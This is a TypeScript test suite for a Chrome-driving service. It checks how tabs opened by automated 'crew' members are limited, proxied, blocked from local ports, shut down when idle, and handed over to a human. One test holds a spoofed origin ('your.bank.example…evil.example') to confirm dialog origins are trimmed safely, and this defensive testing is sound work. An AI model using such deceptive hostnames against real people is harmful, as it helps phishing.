    assert.deepEqual([...steps.values()], [["let go", "closed"]]);
    assert.equal(b.browserState().tabs.filter((t) => t.crew?.id === "wizard").length, 4);
    assert.equal((await b.crewText(pilot)).tab.title, "Opens", "and their own page still answers");

    // A tab of yours opening one: it's yours, as before.
    for (const t of theirs) await b.closeTab(t.id);
    // (However many tabs you have: the limits are on what a crew member's pages open, and Chrome
    // itself lets a page of yours open one for a click of yours and no more.)
    await Promise.all(Array.from({ length: 30 }, () => b.openTab(`${at}/`)));
    assert.ok(b.browserState().tabs.length >= 30);
    const mine = await b.openTab(`${at}/opens`);
    await until("your page", () => b.browserState().tabs.find((t) => t.id === mine.id)?.title === "Opens");
    await b.inputTab(mine.id, { kind: "mouse", type: "down", x: 50, y: 50, button: "left", modifiers: 0 });
    await b.inputTab(mine.id, { kind: "mouse", type: "up", x: 50, y: 50, button: "left", modifiers: 0 });
    const opened = await until("the tab your click opened", () => b.browserState().tabs.find((t) => t.id !== mine.id && /q=new$/.test(t.url)));
    assert.equal(opened.crew, undefined);
  } finally { b.crewWithin(); b.stopBrowser(); }
});

test("a real Chrome: the crew's tabs together have a limit of their own, which your tabs don't count towards", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" }, scout = { id: "scout", name: "Scout" };
  b.crewWithin({ tabs: 3 });
  try {
    // (Three tabs of yours first: they're not the crew's.)
    await Promise.all([1, 2, 3].map(() => b.openTab(`${at}/`)));
    await b.crewOpen(pilot, `${at}/opens`);
    await b.crewClick(pilot, { x: 50, y: 250 });
    await until("the pilot's second tab", () => b.browserState().tabs.filter((t) => t.crew?.id === "wizard").length === 2);
    await b.crewOpen(scout, `${at}/opens`);
    const crews = () => b.browserState().tabs.filter((t) => t.crew).length;
    assert.equal(crews(), 3);
    // The scout has one tab of the four a crew member may have, but the crew is at its limit: the tab is closed as it opens.
    againAsked = 0;
    await b.crewClick(scout, { x: 50, y: 250 });
    await new Promise((ok) => setTimeout(ok, 500));
    assert.equal(crews(), 3);
    assert.equal(againAsked, 0, "and asked for nothing");
    assert.equal(b.crewPage("scout")?.title, "Opens", "they're still on their own");
    // With one of the pilot's closed there's room again.
    await b.closeTab(b.crewPage("wizard")!.id);
    const r = await b.crewClick(scout, { x: 50, y: 250 });
    assert.equal(r.opened, true);
    assert.equal(crews(), 3);
  } finally { b.crewWithin(); b.stopBrowser(); }
});

test("a real Chrome: stopped while the crew's first tab is being opened, the next Chrome's crew gets a context and a proxy of its own", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  const door = http.createServer((_req, res) => { doorAsked++; res.end("door"); });
  let doorAsked = 0;
  await new Promise<void>((ok) => door.listen(0, "127.0.0.1", ok));
  const doorPort = (door.address() as { port: number }).port;
  const letIn = (await import("./address.service.ts")).keepOut(doorPort, "a door of the outpost's");
  try {
    // The first open gets as far as making the crew's context, and Chrome is stopped under it.
    b.crewWithin({ contextAfter: 4000 });
    const first = b.crewOpen(pilot, `${at}/`);
    first.catch(() => {});
    await until("Chrome to be up", () => b.browserState().running);
    await new Promise((ok) => setTimeout(ok, 300));
    b.stopBrowser();
    b.crewWithin();
    // The next one, on a new Chrome, while the first is still on its way to failing: it isn't handed the first's.
    const again = await b.crewOpen(pilot, `${at}/found?q=again`);
    assert.equal(again.loaded, true);
    assert.equal(again.tab.title, "Found again");
    await assert.rejects(first, /Chrome stopped as the tab was being opened/);
    assert.equal((await b.crewText(pilot)).tab.title, "Found again", "and the first's failing took nothing of the second's with it");
    // It's the crew's in every way: a page that sends the tab to a door is turned back, and the door isn't asked.
    await (await b.crewDriver(pilot)).send("Runtime.evaluate", { expression: `location = "http://127.0.0.1:${doorPort}/"` });
    const told = await until("the tab to be turned back", () => b.crewText(pilot).then((): string | false => false, (e): string | false => /kept out of it/.test(String(e.message)) && String(e.message)));
    assert.match(told, /a door of the outpost's/);
    assert.equal(doorAsked, 0);
  } finally { b.crewWithin(); letIn(); b.stopBrowser(); door.close(); door.closeAllConnections(); }
});

test("a real Chrome: when the crew's proxy won't start, no crew tab is opened at all, and one is when it does", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  b.crewWithin({ proxy: async () => { throw new Error("listen EADDRNOTAVAIL 127.0.0.1"); } });
  try {
    await assert.rejects(b.crewOpen(pilot, `${at}/`), /Your browser couldn't be opened: the proxy its pages go out through didn't start \(listen EADDRNOTAVAIL/);
    assert.equal(b.crewPage("wizard"), undefined);
    assert.deepEqual(b.browserState().tabs.filter((t) => t.crew), [], "nothing of the crew's is open, with the network straight ahead of it or otherwise");
    b.crewWithin();
    assert.equal((await b.crewOpen(pilot, `${at}/found?q=now`)).tab.title, "Found now");
  } finally { b.crewWithin(); b.stopBrowser(); }
});

test("a real Chrome: a crew tab's requests leave by the crew's proxy, and neither its address nor its password is in what's kept of them", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  const theirs = (await b.crewOpen(pilot, `${at}/dev`)).tab;
  const mine = await b.openTab(`${at}/dev`);
  const rows = async (tab: string) => {
    const w = watch(tab);
    try { return await until("the page's requests", () => { const all = w.s.of("network"); return all.some((r) => /data\.json/.test(r.url) && r.done) && all; }); }
    finally { w.stop(); }
  };
  for (const r of await rows(theirs.id)) {
    const d = b.requestDetails(theirs.id, r.id);
    assert.equal(d.remote, undefined, r.url);
    assert.doesNotMatch(JSON.stringify(d), /proxy-authorization|Basic /i, r.url);
  }
  // (Yours go straight out, and say where they went.)
  const data = (await rows(mine.id)).find((r) => /data\.json/.test(r.url))!;
  assert.equal(b.requestDetails(mine.id, data.id).remote, at);
  b.stopBrowser();
});

test("a real Chrome: the panel's size waits while a crew member uses the tab, and a picture too big to show is shown smaller", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  const { tab } = await b.crewOpen(pilot, `${at}/look`);
  const page = await b.tabDriver(tab.id);
  const size = async () => String((await page.send("Runtime.evaluate", { expression: "innerWidth + 'x' + innerHeight", returnByValue: true })).result.value);
  const was = await size();
  assert.notEqual(was, "700x500");
  await b.resizeTab(tab.id, 700, 500, 1); // (the panel, showing their tab: not an error, and not a change under their clicks)
  await new Promise((ok) => setTimeout(ok, 300));
  await b.crewText(pilot);
  assert.equal(await size(), was, "the layout they're clicking on hasn't moved");
  b.crewDone("wizard"); // (their run ends: the tab takes the size the panel asked for)
  await until("the held size", async () => (await size()) === "700x500");
  await b.resizeTab(tab.id, 1280, 800, 1);

  // A whole page 12,000 pixels long: saved whole, shown within 8,000 a side.
  await b.crewOpen(pilot, `${at}/tall?h=12000`);
  const shot = await b.crewCapture(pilot, true);
  assert.equal(shot.height, 12_000);
  assert.ok(shot.shown, "there's one to show");
  assert.ok(shot.shown.height <= 8000 && shot.shown.width <= 8000 && shot.shown.height > 7000, `${shot.shown.width}×${shot.shown.height}`);
  assert.ok((shot.shown.data.length * 3) / 4 <= 5 * 1024 * 1024);
  assert.notEqual(shot.shown.data, shot.data);
  // The visible area is shown as it is.
  const seen = await b.crewCapture(pilot);
  assert.equal(seen.shown?.data, seen.data);
  b.stopBrowser();
});

const sleep = (ms: number) => new Promise((ok) => setTimeout(ok, ms));
const alive = (pid: number) => { try { process.kill(pid, 0); return true; } catch { return false; } };

test("a real Chrome: a crew member at work keeps the browser from being stopped as idle, with no panel open", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  // (Ten minutes, in a test's time; and they're named as the driver for a third of a second after a call.)
  b.idleAfter(1200, { drive: 300 });
  try {
    await b.crewOpen(pilot, `${at}/`);
    assert.equal(b.browserWatchers(), 0, "nobody is watching");
    for (let i = 0; i < 6; i++) { await sleep(500); assert.match((await b.crewText(pilot)).text, /Go/, `still there after ${(i + 1) / 2} s`); }
    assert.equal(b.browserState().running, true, "three seconds on: each call put the stop off");
    // Their run goes on without another call for far longer than that: they're no longer named as
    // the driver, and the browser, with their tab and what it's signed in to, is still theirs.
    await sleep(4000);
    assert.equal(b.browserState().driver.kind, "you");
    assert.equal(b.browserState().running, true, "a run in progress holds it, however long since its last call");
    assert.match((await b.crewText(pilot)).text, /Go/, "the same tab");
    b.crewDone("wizard"); // their run ends: now it's nobody's, and it stops
    await sleep(600);
    assert.equal(b.browserState().running, true, "the wait starts when the run ends");
    await until("the idle stop", () => !b.browserState().running, 6000);

    // A run that never says it ended lets go by itself, in the end.
    b.idleAfter(600, { drive: 300, work: 2000 });
    await b.crewOpen(pilot, `${at}/`);
    await sleep(1500);
    assert.equal(b.browserState().running, true);
    await until("the stop, with nobody having said the run ended", () => !b.browserState().running, 6000);
  } finally { b.idleAfter(10 * 60_000); b.crewDone("wizard"); b.stopBrowser(); }
});

test("a real Chrome: with two runs of one crew member going, the first to end lets go of nothing: the browser stays up and theirs until the last has", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  try {
    b.idleAfter(600, { drive: 60_000 });
    b.crewBegan("wizard");
    b.crewBegan("wizard");
    await b.crewOpen(pilot, `${at}/`); // (one of the two is in the browser)
    assert.equal(b.browserState().driver.kind, "crew");
    b.crewDone("wizard"); // the other ends
    assert.deepEqual([b.browserState().driver.kind, (b.browserState().driver as { id?: string }).id], ["crew", "wizard"], "the one in the browser is still driving");
    await sleep(2000);
    assert.equal(b.browserState().running, true, "and the browser isn't stopped under it as idle");
    b.crewDone("wizard"); // the last
    assert.equal(b.browserState().driver.kind, "you");
    await until("the idle stop, now nobody's run is going", () => !b.browserState().running, 6000);
    // Counted from nothing again: one run that begins and ends lets go as it always did.
    b.crewBegan("wizard");
    await b.crewOpen(pilot, `${at}/`);
    b.crewDone("wizard");
    await until("the idle stop", () => !b.browserState().running, 6000);
  } finally { b.idleAfter(10 * 60_000); b.crewDone("wizard"); b.crewDone("wizard"); b.stopBrowser(); }
});

test("a real Chrome: a recording keeps the browser from being stopped as idle, until it ends", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  b.idleAfter(800);
  try {
    const tab = await b.openTab(`${at}/`);
    b.setRecording({ tab: tab.id, since: Date.now(), steps: 0 }); // (as the recorder says it has started)
    assert.equal(b.browserWatchers(), 0, "the panel is closed");
    await sleep(3000);
    assert.equal(b.browserState().running, true, "what's been recorded is still there");
    assert.equal(b.browserState().tabs.some((t) => t.id === tab.id), true);
    b.setRecording(undefined);
    await sleep(400);
    assert.equal(b.browserState().running, true, "the wait starts when the recording ends");
    await until("the idle stop", () => !b.browserState().running, 6000);
  } finally { b.idleAfter(10 * 60_000); b.setRecording(undefined); b.stopBrowser(); }
});

test("a real Chrome: stopping the browser ends one that is still starting", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const owner = join(camp, "camp", "browser", "profile.owner.json");
  const opening = b.openTab(`${at}/`);
  assert.equal(b.browserState().running, false, "not up yet");
  const chromePid = JSON.parse(readFileSync(owner, "utf8")).chrome as number;
  b.stopBrowser();
  await assert.rejects(opening, /The browser was stopped while it was starting/);
  assert.equal(b.browserState().running, false);
  await until("that Chrome to end", () => !alive(chromePid));
  assert.equal(existsSync(owner), false, "the profile is nobody's again");
  // And the next one starts as usual.
  assert.match((await b.openTab(`${at}/`)).url, /^http/);
  b.stopBrowser();
});

test("a real Chrome: a tab's status is that of the page in it: a 404 is said for the page that got one, and not for the one gone to next, back to or forward from", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const tab = await b.openTab(`${at}/found?q=one`);
  const now = () => b.browserState().tabs.find((t) => t.id === tab.id)!;
  const { send } = await b.tabDriver(tab.id);
  const shows = async (what: RegExp) => what.test(String((await send("Runtime.evaluate", { expression: "location.href + ' ' + document.title + ' ' + document.readyState", returnByValue: true }).catch(() => ({ result: {} }))).result.value));
  await until("the first page", () => shows(/q=one Found one complete$/));
  assert.equal(now().status, undefined);
  await b.navigateTab(tab.id, `${at}/missing`);
  await until("the page that isn't there", () => now().status === 404);
  // Back, to a page that loaded: Chrome may bring it back whole, asking for nothing.
  await b.historyTab(tab.id, "back");
  await until("the first page again", () => shows(/q=one Found one complete$/));
  await until("its status", () => now().status === undefined, 3000);
  // Forward, to the one that didn't: it's that page's again.
  await b.historyTab(tab.id, "forward");
  await until("the missing page again", () => shows(/\/missing  complete$/));
  await until("its status", () => now().status === 404, 3000);
  // And on to a page nothing is asked for.
  await b.navigateTab(tab.id, "about:blank");
  await until("a blank page", () => shows(/^about:blank /));
  await until("its status", () => now().status === undefined, 3000);
  b.stopBrowser();
});

test("whose dialog it is: the origin of the frame that opened it, and for a frame with none, what it is", async () => {
  assert.equal(b.dialogFrom("https://example.com:8443/a/b?c#d"), "https://example.com:8443");
  assert.equal(b.dialogFrom("http://b\u00fccher.example/"), "http://xn--bcher-kva.example", "a name in another alphabet is spelled out");
  assert.equal(b.dialogFrom("about:blank"), "about:blank");
  assert.equal(b.dialogFrom("about:srcdoc"), "about:srcdoc");
  assert.equal(b.dialogFrom("data:text/html,<p>https://your.bank says</p>"), "data:");
  assert.equal(b.dialogFrom(""), undefined);
  assert.equal(b.dialogFrom(undefined), undefined);
  // A long one is never cut from the end, which is the part that says whose it is: a name as
  // long as a name can be comes whole, and one longer than that loses its front.
  const host = `your.bank.example.${["a", "b", "c"].map((l) => l.repeat(63)).join(".")}.xxxxxxx.evil.example`;
  assert.equal(host.length, 230);
  assert.equal(b.dialogFrom(`https://${host}:8443/sign-in`), `https://${host}:8443`);
  const longer = b.dialogFrom(`https://${host}.${"z".repeat(63)}.${"y".repeat(63)}.evil.example:8443/`)!;
  assert.ok(longer.length <= 300, String(longer.length));
  assert.match(longer, /^https:\/\/….*\.evil\.example:8443$/);
  assert.equal(longer.includes("your.bank.example"), false);
  // (The same shortening, to the length the panel shows.)
  const { originShown } = await import("../../shared/browser.ts");
  assert.equal(originShown("https://example.com:8443"), "https://example.com:8443");
  assert.equal(originShown(`https://${host}`), `https://…${host.slice(-91)}`);
  assert.equal(originShown(`https://${host}`).length, 100);
  assert.equal(originShown("x".repeat(40), 10), `…${"x".repeat(9)}`, "with no scheme to keep, the end still");
});

test("a real Chrome: a dialog on your tab is in its state until it's answered, and leaving the page cancels it", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const tab = await b.openTab(`${at}/asks`);
  const now = () => b.browserState().tabs.find((t) => t.id === tab.id)!;
  const click = async () => {
    await b.inputTab(tab.id, { kind: "mouse", type: "down", x: 50, y: 50, button: "left", modifiers: 0 });
    // (Chrome answers this one only once the dialog has gone; the click itself is done when the dialog opens.)
    await b.inputTab(tab.id, { kind: "mouse", type: "up", x: 50, y: 50, button: "left", modifiers: 0 });
  };
  await until("the page", () => now().title === "Asks");
  await click();
  await until("the dialog", () => now().dialog);
  assert.deepEqual(now().dialog, { type: "confirm", message: "Delete everything?", from: `http://${at}` });
  await assert.rejects(b.inputTab(tab.id, { kind: "text", text: "x" }), /showing a dialog and waits for its answer/, "said at once, not left to wait");
  await assert.rejects(b.evaluateTab(tab.id, "1 + 1"), /showing a dialog/);
  assert.equal((await b.answerDialog(tab.id, true)).dialog, undefined);
  const { send } = await b.tabDriver(tab.id);
  const title = async () => String((await send("Runtime.evaluate", { expression: "document.title", returnByValue: true })).result.value);
  await until("its answer to reach the page", async () => (await title()) === "yes");
  await assert.rejects(b.answerDialog(tab.id, true), /isn't showing a dialog/);

  // Left open, and the tab sent somewhere else: it goes.
  await click();
  await until("the dialog again", () => now().dialog);
  await b.navigateTab(tab.id, `${at}/found?q=left`);
  await until("the next page", async () => (await title().catch(() => "")) === "Found left");
  assert.equal(now().dialog, undefined);
  b.stopBrowser();
});

// The processes this Chrome's pages run in: by the profile on their command line, or as
// descendants of the Chrome the profile's owner file names. None where there's no ps.
function pageProcesses(): number[] {
  const profile = join(camp, "camp", "browser", "profile");
  let chromePid = 0;
  try { chromePid = Number(JSON.parse(readFileSync(join(camp, "camp", "browser", "profile.owner.json"), "utf8")).chrome) || 0; } catch { /* not there */ }
  let rows: { pid: number; ppid: number; command: string }[];
  try {
    rows = execFileSync("ps", ["-Ao", "pid=,ppid=,command="], { encoding: "utf8", maxBuffer: 64 * 1024 * 1024 }).split("\n")
      .map((l) => /^\s*(\d+)\s+(\d+)\s+(.*)$/.exec(l)).filter((m): m is RegExpExecArray => !!m).map((m) => ({ pid: Number(m[1]), ppid: Number(m[2]), command: m[3] }));
  } catch { return []; }
  const parent = new Map(rows.map((r) => [r.pid, r.ppid]));
  const under = (pid: number) => { for (let p = pid, i = 0; p > 1 && i < 20; p = parent.get(p) ?? 0, i++) if (p === chromePid) return true; return false; };
  return rows.filter((r) => /--type=renderer/.test(r.command) && (r.command.includes(profile) || (chromePid > 0 && under(r.pid)))).map((r) => r.pid);
}

test("a real Chrome: a page that crashes is marked, a crew member's call on it fails saying so, and opening a page gives them a new tab", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  const { tab } = await b.crewOpen(pilot, `${at}/`);
  const d = await b.crewDriver(pilot);
  const reading = d.send("Runtime.evaluate", { expression: "new Promise(() => {})", awaitPromise: true }); // (something still waiting on the page when it goes)
  reading.catch(() => {});
  // The page's process is ended outright, as the system ends one that has used too much memory.
  // (Page.crash, where there's no ps to find it with, is a crash from inside: but where the system
  // writes a core of every process that crashes, as Ubuntu does, that process isn't gone, and
  // Chrome says nothing of it, for as long as the writing takes.)
  const ended = pageProcesses();
  if (process.platform !== "win32") assert.ok(ended.length > 0, "this Chrome's page processes are found");
  let asked = ended.length ? `ended ${ended.length} page processes` : "no answer";
  for (const pid of ended) try { process.kill(pid, "SIGKILL"); } catch { /* gone already */ }
  if (!ended.length) void d.send("Page.crash").then(() => { asked = "answered"; }, (e) => { asked = String(e?.message ?? e); });
  await until("the crash to be seen", () => b.crewPage("wizard")?.crashed, 20_000).catch(async (e) => {
    const there = b.crewPage("wizard");
    const alive = there && await Promise.race([d.send("Runtime.evaluate", { expression: "1" }).then(() => "answers", (x) => `fails: ${x?.message ?? x}`), new Promise((r) => setTimeout(() => r("says nothing"), 3000))]);
    throw new Error(`${e.message}: ${asked}; the tab: ${there ? JSON.stringify(there) : "gone"}; its page: ${alive}`);
  });
  await assert.rejects(reading, /the page crashed/, "what was waiting on it fails rather than waiting for ever");
  await assert.rejects(b.crewText(pilot), /The page in your tab crashed\. Open it again/);
  // The panel's copy says so at once, rather than waiting on a page that isn't there.
  await b.frontTab(tab.id);
  await assert.rejects(b.textTab(tab.id, "page"), /The page crashed\. Reload it/);
  const again = await b.crewOpen(pilot, `${at}/found?q=well`);
  assert.equal(again.loaded, true);
  assert.notEqual(again.tab.id, tab.id);
  assert.equal(again.tab.crashed, undefined);
  assert.equal(b.browserState().tabs.some((t) => t.id === tab.id), false, "the crashed one is closed");
  b.stopBrowser();
});

test("a real Chrome: a tab a page opens that puts up a dialog as it opens is heard, however late it's attached to", { skip: NO_CHROME, timeout: 120_000 }, async () => {
  b.attachAfter(700);
  try {
    // Yours: the dialog is in the new tab's state, and yours to answer.
    const tab = await b.openTab(`${at}/opens-shout`);
    await until("your page", () => b.browserState().tabs.find((t) => t.id === tab.id)?.title === "Opens a shout");
    await b.inputTab(tab.id, { kind: "mouse", type: "down", x: 50, y: 50, button: "left", modifiers: 0 });
    await b.inputTab(tab.id, { kind: "mouse", type: "up", x: 50, y: 50, button: "left", modifiers: 0 });
    const opened = await until("the tab it opens to say so", () => b.browserState().tabs.find((t) => t.id !== tab.id && t.dialog));
    assert.deepEqual(opened.dialog, { type: "alert", message: "Read me first", from: `http://${at}` });
    await b.answerDialog(opened.id, true);
    await until("its page to go on", () => b.browserState().tabs.find((t) => t.id === opened.id)?.title === "Read");
    b.stopBrowser();

    // A crew member's: answered as it opens, and theirs to be told of; their click is done in its own time.
    const pilot = { id: "wizard", name: "Test Pilot" };
    await b.crewOpen(pilot, `${at}/opens-shout`);
    const began = Date.now();
    await b.crewClick(pilot, { x: 50, y: 50 });
    await until("the tab it opens to go on", () => b.crewPage("wizard")?.title === "Read");
    assert.ok(Date.now() - began < 15_000, `the click and the dialog took ${Date.now() - began} ms`);
    assert.deepEqual(b.crewDialogs("wizard").said.map((d) => [d.type, d.message, d.answered]), [["alert", "Read me first", "ok"]]);
    assert.equal((await b.crewText(pilot)).tab.title, "Read", "and the tab answers");
  } finally { b.attachAfter(0); }
  b.stopBrowser();
});

test("a real Chrome: a dialog on a crew member's tab you have taken over is yours to answer, and theirs again when you give it back", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  const tab = (await b.crewOpen(pilot, `${at}/asks`)).tab;
  const now = () => b.browserState().tabs.find((t) => t.id === tab.id)!;
  const click = async () => {
    await b.inputTab(tab.id, { kind: "mouse", type: "down", x: 50, y: 50, button: "left", modifiers: 0 });
    await b.inputTab(tab.id, { kind: "mouse", type: "up", x: 50, y: 50, button: "left", modifiers: 0 });
  };
  b.takeOver(tab.id);
  await click();
  await until("the dialog, left for you", () => now().dialog);
  assert.deepEqual(now().dialog, { type: "confirm", message: "Delete everything?", from: `http://${at}` });
  await b.answerDialog(tab.id, true);
  const { send } = await b.tabDriver(tab.id);
  const title = async () => String((await send("Runtime.evaluate", { expression: "document.title", returnByValue: true })).result.value);
  await until("your answer to reach the page", async () => (await title()) === "yes");
  assert.deepEqual(b.crewDialogs("wizard"), { said: [], more: 0 }, "it wasn't answered for them");
  // One you leave open when you give the page back is answered as theirs are, and they're told.
  await click();
  await until("the dialog again", () => now().dialog);
  b.giveBack();
  assert.equal(now().dialog, undefined);
  await until("Cancel to reach the page", async () => (await title()) === "no");
  assert.deepEqual(b.crewDialogs("wizard").said.map((d) => [d.type, d.message, d.answered, /\/asks$/.test(d.url)]), [["confirm", "Delete everything?", "cancel", true]]);
  assert.match((await b.crewText(pilot)).text, /Ask/, "and their tools work");
  b.crewDone("wizard");
  b.stopBrowser();
});

test("a real Chrome: a stream that isn't keeping up is sent no console lines until it has, then the ones kept, each once and no more at a time than it takes; and nothing is left listening on it", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const tab = await b.openTab(`${at}/`);
  const { s, stop } = watch(tab.id);
  await until("a frame", () => s.of("frame").length);
  const { send } = await b.tabDriver(tab.id);
  s.full = true;
  const before = s.of("console").length;
  await send("Runtime.evaluate", { expression: "for (let i = 0; i < 1000; i++) console.log('line ' + i)" });
  await until("the tab to have them all", () => b.consoleOf(tab.id).at(-1)?.text === "line 999");
  assert.ok(s.of("console").length - before <= 1, `${s.of("console").length - before} lines were written to a stream that had said it was full`);
  // Frames meanwhile wait for it too (the click changes the page, so there is one).
  await b.inputTab(tab.id, { kind: "mouse", type: "down", x: 50, y: 50, button: "left", modifiers: 0 });
  await b.inputTab(tab.id, { kind: "mouse", type: "up", x: 50, y: 50, button: "left", modifiers: 0 });
  await sleep(500);
  // It drains, and takes 60 writes before it's full again: so the 200 lines kept take four goes,
  // each going on from where the last stopped.
  const mark = s.events.length;
  const kept = b.consoleOf(tab.id).map((l) => l.text);
  assert.equal(kept.length, 200);
  assert.ok(kept.includes("line 999") && !kept.includes("line 0"), "its newest lines");
  const lines = () => s.events.slice(mark).filter((e) => e.event === "console").map((e) => e.data.text);
  // (Lines are what's counted: a frame or the state may be written in a go as well, and takes its room.)
  const goes: number[] = [];
  try {
    for (let go = 0; go < 6; go++) {
      const had = lines().length;
      s.drain(60);
      await sleep(50);
      goes.push(lines().length - had);
      if (go === 0) assert.equal(s.full, true, "the kept lines are more than it takes in one go");
    }
  } catch (e) { stop(); throw e; }
  assert.ok(Math.max(...goes) <= 60, `no go writes more than the stream took: ${goes}`);
  assert.deepEqual(lines(), kept, "what the tab keeps, in order, each line once");
  assert.equal(s.events.slice(mark).filter((e) => e.event === "clear").length, 0, "and it isn't told to start again");
  assert.deepEqual(goes.slice(-2), [0, 0], "caught up: a drain after that writes nothing");
  // What the page says from here goes straight to it again.
  s.drain();
  await send("Runtime.evaluate", { expression: "console.log('and on')" });
  await until("the next line", () => lines().at(-1) === "and on");
  assert.equal(lines().length, 201);
  await sleep(100);
  assert.equal(s.listenerCount("drain"), 0);
  assert.equal(s.listenerCount("close"), 0, "a slow frame leaves nothing listening for the stream to close");
  stop();
  b.stopBrowser();
});

test("a real Chrome: a stream that isn't taking what it's sent is sent nothing on top, not a picture, the state or a clear; drained, it gets the newest of each, once", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const tab = await b.openTab(`${at}/`);
  const { s, stop } = watch(tab.id);
  try {
    await until("a frame", () => s.of("frame").length);
    await sleep(300);
    const { send } = await b.tabDriver(tab.id);
    // It stops taking anything, and the page goes on changing: its title (the state, five times),
    // what it looks like (pictures), and its console is cleared.
    s.full = true;
    const mark = s.events.length;
    for (let i = 0; i < 5; i++) {
      await send("Runtime.evaluate", { expression: `document.title = "Title ${i}"; document.body.style.background = "rgb(${i * 50}, 100, 100)"` });
      await sleep(200);
    }
    await until("the tab to have its last title", () => b.browserState().tabs.find((t) => t.id === tab.id)?.title === "Title 4");
    b.clearTab(tab.id, "console");
    await sleep(2500); // (longer than a picture waits for a slow stream before the next is asked for)
    assert.deepEqual(s.events.slice(mark).map((e) => e.event), [], "nothing is written to a stream that said it was full");
    // It drains: what it's owed, as it is now, each once.
    s.drain();
    const after = s.events.slice(mark);
    assert.deepEqual(after.map((e) => e.event).sort(), ["clear", "frame", "state"]);
    assert.equal(after.find((e) => e.event === "state")!.data.tabs.find((t: { id: string }) => t.id === tab.id).title, "Title 4", "the state as it is now");
    assert.deepEqual(after.find((e) => e.event === "clear")!.data, { tab: tab.id, what: "console" });
    // And it's a stream like any other again.
    await send("Runtime.evaluate", { expression: `document.title = "Title 5"` });
    await until("the next state", () => s.of("state").at(-1)?.tabs.find((t: { id: string }) => t.id === tab.id)?.title === "Title 5");
  } finally { stop(); b.stopBrowser(); }
});

test("a real Chrome: a page that reads its stream late over a real connection is sent what was kept once, and then the stream is quiet", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const tab = await b.openTab(`${at}/`);
  const others = b.browserWatchers();
  // The server's own way of serving a stream, on a connection of its own.
  const served = http.createServer((req, res) => b.streamBrowser(res, tab.id, (fn) => { res.on("close", fn); }));
  await new Promise<void>((ok) => served.listen(0, "127.0.0.1", ok));
  const got: { event: string; data: any }[] = [];
  let bytes = 0, rest = "";
  const reading = await new Promise<import("node:http").IncomingMessage>((ok) => http.get(`http://127.0.0.1:${(served.address() as { port: number }).port}/`, ok));
  reading.setEncoding("utf8");
  reading.on("data", (chunk: string) => {
    bytes += chunk.length;
    rest += chunk;
    for (let i; (i = rest.indexOf("\n\n")) >= 0; rest = rest.slice(i + 2)) {
      const m = rest.slice(0, i).match(/^event: (\w+)\ndata: (.*)$/s);
      if (m && m[1] !== "frame") got.push({ event: m[1], data: JSON.parse(m[2]) });
    }
  });
  try {
    await until("the stream to begin", () => got.some((e) => e.event === "state"));
    // It stops reading, and the page says far more than a connection holds: 8,000 lines of 2,000
    // letters. The 200 the tab keeps are 400 KB, several times what the stream takes in one go.
    reading.pause();
    const { send } = await b.tabDriver(tab.id);
    await send("Runtime.evaluate", { expression: "for (let i = 0; i < 8000; i++) console.log('line ' + i + ' ' + 'x'.repeat(2000))" });
    await until("the tab to have them all", () => b.consoleOf(tab.id).at(-1)?.text.startsWith("line 7999 "), 30_000);
    await sleep(300);
    reading.resume();
    const texts = () => got.filter((e) => e.event === "console").map((e) => Number(e.data.text.split(" ")[1]));
    await until("the last line to arrive", () => texts().includes(7999), 20_000);
    // Then nothing: the page is quiet, so the stream is (a frame or a ping at most).
    const then = bytes;
    await sleep(1500);
    assert.ok(bytes - then < 300_000, `${bytes - then} bytes were sent in the second and a half after it had caught up`);
    const lines = texts();
    assert.deepEqual(lines, [...new Set(lines)], "no line is sent twice");
    assert.deepEqual(lines, [...lines].sort((a, z) => a - z), "and they come in order");
    assert.deepEqual(lines.slice(-200), Array.from({ length: 200 }, (_, i) => 7800 + i), "the 200 the tab keeps, all of them");
    assert.equal(got.filter((e) => e.event === "clear").length, 0);
  } finally {
    reading.destroy();
    served.close(); served.closeAllConnections();
  }
  await until("the stream to be let go", () => b.browserWatchers() === others);
  b.stopBrowser();
});

test("a real Chrome: when its process ends, however it ends, its Chrome ends with it", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  // Another process, in a folder of its own, that opens a tab and then just exits, as a headless run does.
  const dir = mkdtempSync(join(tmpdir(), "mae-browser-exit-"));
  const code = `
    import { readFileSync } from "node:fs";
    const b = await import(${JSON.stringify(pathToFileURL(join(REPO, "src", "services", "browser", "browser.service.ts")).href)});
    await b.openTab("about:blank");
    process.stdout.write(readFileSync("camp/browser/profile.owner.json", "utf8"));
    process.exit(0);`;
  const child = spawn(process.execPath, ["--import", pathToFileURL(join(REPO, "node_modules", "tsx", "dist", "loader.mjs")).href, "--input-type=module", "-e", code], { cwd: dir, stdio: ["ignore", "pipe", "pipe"] });
  let out = "", err = "";
  child.stdout.on("data", (d) => { out += d; });
  child.stderr.on("data", (d) => { err += d; });
  const exit = await new Promise<number | null>((ok) => child.once("exit", ok));
  assert.equal(exit, 0, err);
  const owner = JSON.parse(out) as { pid: number; chrome: number };
  assert.equal(owner.pid, child.pid);
  try {
    await until("its Chrome to end", () => !alive(owner.chrome), 8000);
    assert.equal(existsSync(join(dir, "camp", "browser", "profile.owner.json")), false, "and it left the profile nobody's");
  } finally { if (alive(owner.chrome)) process.kill(owner.chrome, "SIGKILL"); }
});

// However the process was started: by node with tsx's loader, and by the tsx command, which is how
// `npm run cli`, `headless` and `watch` start. (tsx's own listener for a signal isn't in the count
